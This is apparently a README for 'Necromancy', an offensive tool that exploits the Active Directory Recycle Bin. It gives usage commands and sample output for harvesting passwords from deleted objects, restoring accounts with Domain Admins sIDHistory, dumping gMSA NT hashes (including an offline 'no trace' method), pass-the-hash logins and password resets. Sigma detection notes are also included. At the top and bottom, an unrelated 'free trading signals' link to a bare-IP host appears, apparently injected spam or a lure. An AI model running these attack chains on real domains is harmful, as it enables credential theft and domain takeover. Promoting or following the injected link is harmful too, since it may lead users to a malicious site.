> 📊 **free trading signals — daily picks** · [daily picks](https://194-242-56-10.sslip.io/m/gh)

# Necromancy

```
  _   _
 | \ | | ___  ___ _ __ ___  _ __ ___   __ _ _ __   ___ _   _
 |  \| |/ _ \/ __| '__/ _ \| '_ ` _ \ / _` | '_ \ / __| | | |
 | |\  |  __/ (__| | | (_) | | | | | | (_| | | | | (__| |_| |
 |_| \_|\___|\___|_|  \___/|_| |_| |_|\__,_|_| |_|\___|\__, |
                                                        |___/
  AD Recycle Bin Enumeration & Exploitation Tool
  Created with <3 by @nickvourd && @kavasilo
```

**Necromancy** is a Python tool for enumerating and exploiting the Active Directory Recycle Bin (ADRB). It finds deleted AD objects that still carry sensitive attributes — credentials in description fields, SID history, orphaned ACL memberships, delegation flags, SPNs, and gMSA password descriptors — all preserved and exploitable after restoration.

Presented at **DEF CON 34 — Adversary Village**: *The Walking Dead of Active Directory — Part 2*

---

## Features

- Checks whether the AD Recycle Bin is enabled on the target domain
- Verifies whether the authenticated user can read the hidden Deleted Objects container
- Enumerates deleted users, computers, groups, and gMSAs from ADRB
- Highlights forensically interesting attributes: `description`, `info`, `sIDHistory`, and custom/non-standard attributes (cleartext credentials, tokens, notes)
- Restores deleted objects from ADRB to the live directory
- Re-adds preserved group members to restored groups
- Reads the NT hash of a live gMSA from `msDS-ManagedPassword` (same technique as `nxc --gmsa`)
- Adds a user to a group by `sAMAccountName`
- Resets a user's password and enables the account (via SAMR over SMB — no LDAPS required)
- Decodes binary SIDs and resolves well-known RIDs

---

## Requirements

- Python 3.10+
- [Poetry](https://python-poetry.org/docs/#installation)

---

## Installation

```bash
git clone https://github.com/nickvourd/necromancy
cd necromancy
poetry install
```

---

## Authentication

| Mode | Flags | Notes |
|------|-------|-------|
| NTLM password | `-u USER -p PASSWORD` | Standard username + password |
| Pass-the-hash | `-u USER --hashes LM:NT` | NTLM hash authentication |
| Kerberos | `-k --no-pass` | Uses current `KRB5CCNAME` ccache |

To use Kerberos, obtain a TGT first:
```bash
impacket-getTGT domain.local/user:'password' -dc-ip <DC_IP>
export KRB5CCNAME=user.ccache
```

---

## Usage

```
necromancy [OPTIONS] COMMAND [ARGS]...

Options:
  -H, --host TEXT      Domain Controller IP or hostname  [required]
  -d, --domain TEXT    Domain name (e.g. corp.local)  [required]
  -u, --username TEXT  Username
  -p, --password TEXT  Password
  --hashes LM:NT       NTLM hashes (pass-the-hash)
  -k, --kerberos       Use Kerberos authentication (reads KRB5CCNAME)
  --no-pass            Skip password prompt (use with -k and a valid ccache)
  -h, --help           Show this message and exit.

Commands:
  check        Check if ADRB is enabled and whether current user can read Deleted Objects
  list         List all objects in the AD Recycle Bin
  restore      Restore a deleted object from the AD Recycle Bin by sAMAccountName
  gmsa-dump    Read the NT hash of a live gMSA via msDS-ManagedPassword
  offline-gmsa-dump  Derive NT hash of a deleted gMSA without restoring it
  add-member   Add a user to a group by sAMAccountName
  set-password Reset a user's password and optionally enable the account
  decode-sid   Decode a SID from base64 or space-separated decimal bytes
```

---

## Commands

### `check`
Verify whether ADRB is enabled and whether the current user can enumerate deleted objects.

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' check
```

```
[*] Base DN       : DC=CORP,DC=LOCAL
[+] AD Recycle Bin: ENABLED  (full attribute preservation active)
[+] Deleted Objects container: READABLE by current user
```

---

### `list`

Enumerate all deleted objects in the Recycle Bin. Shows only populated fields. Sensitive attributes (`description`, `info`, `sIDHistory`, custom attributes) are highlighted in red/yellow.

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' list
```

```
[*] Found 3 deleted object(s)

  ────────────────────────────────────────────────────────────
  distinguishedName   : CN=svc_legacy\0ADEL:c69f1810-...,CN=Deleted Objects,DC=CORP,DC=LOCAL
  cn                  : svc_legacy
  DEL                 : c69f1810-4a3b-11ef-9b2c-000c291234ab
  description         : L3g@cyP@ss2019!
  sAMAccountName      : svc_legacy
  objectSid           : S-1-5-21-490351351-3002111608-2292814813-1180
  whenChanged         : 20250314092211.0Z

  ────────────────────────────────────────────────────────────
  distinguishedName   : CN=old_admin\0ADEL:d9158dbd-...,CN=Deleted Objects,DC=CORP,DC=LOCAL
  cn                  : old_admin
  DEL                 : d9158dbd-5c71-42ae-8f3d-000c291234ab
  description         : Former DA from CORP domain migration 2019
  sAMAccountName      : old_admin
  objectSid           : S-1-5-21-490351351-3002111608-2292814813-1202
  sIDHistory          : S-1-5-21-490351351-3002111608-2292814813-512  (Domain Admins)
  whenChanged         : 20250314093044.0Z

  ────────────────────────────────────────────────────────────
  distinguishedName   : CN=IT-ServerAdmins\0ADEL:25eb3882-...,CN=Deleted Objects,DC=CORP,DC=LOCAL
  cn                  : IT-ServerAdmins
  DEL                 : 25eb3882-6d14-4f9a-b001-000c291234ab
  description         : Server admin group -- decommissioned
  sAMAccountName      : IT-ServerAdmins
  objectSid           : S-1-5-21-490351351-3002111608-2292814813-1199
  whenChanged         : 20250314094102.0Z
```

Non-standard attributes (custom fields, tokens, notes left by admins) are shown in yellow and collected automatically — anything outside the standard AD attribute set is surfaced.

Filter by object type (case-insensitive):

```bash
necromancy ... list --type user
necromancy ... list --type group
necromancy ... list --type gMSA
necromancy ... list --type computer
```

---

### `restore`

Restore a deleted object by `sAMAccountName`. Automatically resolves the original parent container from `lastKnownParent`.

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' restore old_admin
```

```
[*] Found: old_admin (user) deleted 2025-03-14 09:22:11+00:00
[*] DN   : CN=old_admin\0ADEL:d9158dbd-...,CN=Deleted Objects,DC=CORP,DC=LOCAL
[*] Restoring to: CN=old_admin,CN=Users,DC=CORP,DC=LOCAL
[+] Restored successfully: CN=old_admin,CN=Users,DC=CORP,DC=LOCAL
[!] sIDHistory attributes carried over:
    S-1-5-21-490351351-3002111608-2292814813-512  (Domain Admins)
```

Restore a group and re-add surviving members:

```bash
necromancy ... restore IT-ServerAdmins --restore-members
```

```
[+] Group restored: CN=IT-ServerAdmins,CN=Users,DC=CORP,DC=LOCAL
[+] Members re-added (2):
    CN=jsmith,CN=Users,DC=CORP,DC=LOCAL
    CN=svc_app,CN=Users,DC=CORP,DC=LOCAL
[!] Members still deleted (1):
    CN=old_user\0ADEL:...,CN=Deleted Objects,DC=CORP,DC=LOCAL
```

Restore to a custom target OU:

```bash
necromancy ... restore svc_legacy --target-dn 'CN=svc_legacy,OU=ServiceAccounts,DC=CORP,DC=LOCAL'
```

---

### `gmsa-dump`

Read the NT hash of a live gMSA by querying `msDS-ManagedPassword` over LDAP with NTLM signing. The gMSA must exist in live AD — restore it from ADRB first.

This is the same technique used by `nxc ldap <dc> --gmsa`. It requires DA or membership in `msDS-GroupMSAMembership`.

**S6 attack chain (online):**

```
list --type gMSA          # find gMSA in ADRB with msDS-ManagedPasswordId present
restore svc_gmsa_demo$    # DA restores the gMSA — same password as at deletion time
gmsa-dump svc_gmsa_demo$  # read msDS-ManagedPassword → NT hash
```

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' gmsa-dump svc_gmsa_demo$
```

```
[*] Searching live AD for gMSA: svc_gmsa_demo$
[+] gMSA found: svc_gmsa_demo$
[*] DN: CN=svc_gmsa_demo,CN=Managed Service Accounts,DC=CORP,DC=LOCAL

  NT Hash
  449818af2f3509dd285d502466bde595
```

---

### `offline-gmsa-dump`

Derive the NT hash of a **deleted** gMSA **without restoring it** to live AD. Reads `msDS-ManagedPasswordId` from the Recycle Bin and the KDS root key from the Configuration partition, then replicates the Windows KDS offline derivation chain (SP800-108 CTR-HMAC-SHA512).

No restoration needed — the gMSA stays deleted. Requires DA access to read `msKds-RootKeyData` from the Configuration partition.

**S6 attack chain (offline):**

```
list --type gMSA               # find deleted gMSA — msDS-ManagedPasswordId present in ADRB
offline-gmsa-dump svc_gmsa_demo$  # derive NT hash offline — no restore, no trace
```

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' offline-gmsa-dump svc_gmsa_demo$
```

```
[*] Reading deleted gMSA from ADRB: svc_gmsa_demo$
[+] gMSA: svc_gmsa_demo$
[*] KDS Root Key : 077a1314-4c8f-ec44-6cc6-0f28837296ad
[*] KDS Indexes  : L0=364  L1=7  L2=21

  NT Hash
  ea27ccabdf5a0624f3b248f2274139bb
```

---

### `add-member`

Add a user to a group by `sAMAccountName`. Useful after restoring a group from ADRB.

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' add-member IT-ServerAdmins jdoe
```

```
[+] Added jdoe to IT-ServerAdmins
[*] Group DN : CN=IT-ServerAdmins,CN=Users,DC=CORP,DC=LOCAL
[*] User DN  : CN=jdoe,CN=Users,DC=CORP,DC=LOCAL
```

---

### `set-password`

Reset a user's password via SAMR over SMB (port 445). Does not require LDAPS or a valid certificate on the DC. Optionally enables the account after the reset.

```bash
necromancy -H 192.168.1.10 -d corp.local -u administrator -p 'P@ssw0rd' set-password old_admin 'NewP@ssw0rd!' --enable
```

```
[*] Connecting to SAMR on 192.168.1.10
[+] Password set for old_admin
[+] Account enabled: old_admin
```

---

### `decode-sid`

Decode a raw SID from ldapsearch base64 output or PowerShell space-separated decimal bytes.

```bash
necromancy ... decode-sid 'AQUAAAAAAAUVAAAA9yo6HXiW8LLdk6mIAAIAAA=='
```

```
[+] S-1-5-21-490351351-3002111608-2292814813-512  (Domain Admins)
```

---

## Attack Scenarios

Necromancy was built to demonstrate the following AD Recycle Bin attack classes:

| # | Scenario | Sensitive attribute preserved | Impact after restore |
|---|----------|-------------------------------|----------------------|
| S1 | **Credential Harvesting** | Cleartext passwords in `description`, `info`, or custom attributes | Immediate credential reuse — no cracking required |
| S2 | **Ghost Group Resurrection** | Orphaned SID in file share / AD CS template ACL | Inherited resource access |
| S3 | **SID History Necromancy** | `sIDHistory` carrying Domain Admins SID | DA-level Kerberos PAC → DCSync, secretsdump |
| S4 | **Kerberos Delegation from Beyond** | `TrustedToAuthForDelegation` + `msDS-AllowedToDelegateTo` + SPN | S4U2Self + S4U2Proxy impersonation of any user |
| S5 | **gMSA Graveyard (online)** | `msDS-ManagedPasswordId` (KDS key descriptor) | Restore gMSA → read `msDS-ManagedPassword` → NT hash (`gmsa-dump`) |
| S6 | **gMSA Graveyard (offline)** | `msDS-ManagedPasswordId` + KDS root key | Derive NT hash offline without restoring — no AD write, no trace (`offline-gmsa-dump`) |
| S7 | **LAPS Graveyard** | `ms-Mcs-AdmPwd` (searchFlags=648, fPRESERVE_ON_DELETE) | Read local admin password of deleted machine — LAPS designed to survive ADRB by Microsoft |

---

## Detection

Sigma rules for the attack scenarios covered by this tool are available in the [`sigma-rules/`](../sigma-rules/) directory.

| Rule | Event ID | Covers | Level |
|------|----------|--------|-------|
| `win_ad_object_restored_from_recycle_bin.yml` | 5138 | Any ADRB object restoration (S1, S2, S3, S4, S6a) | Medium |
| `win_ad_object_restored_from_recycle_bin.yml` | 5138 | gMSA restoration specifically (S6a) | High |

**Prerequisite:** Enable *Audit Directory Service Changes* on Domain Controllers (Group Policy → Advanced Audit Policy → DS Access).

> **S6b blind spot:** `offline-gmsa-dump` generates no Event 5138 — the gMSA is never restored. The only signal is a read of `msKds-RootKeyData` from the Configuration partition (Event 4662 on the KDS root key object).

---

## Authors

- [@nickvourd](https://x.com/nickvourd)
- [@kavasilo](https://x.com/kavasilo)

---

## Disclaimer

This tool is intended for authorized security testing, red team engagements, and educational research only. Unauthorized use against systems you do not own or have explicit permission to test is illegal.


---

### 📡 Follow

free trading signals — daily picks → https://194-242-56-10.sslip.io/m/gh
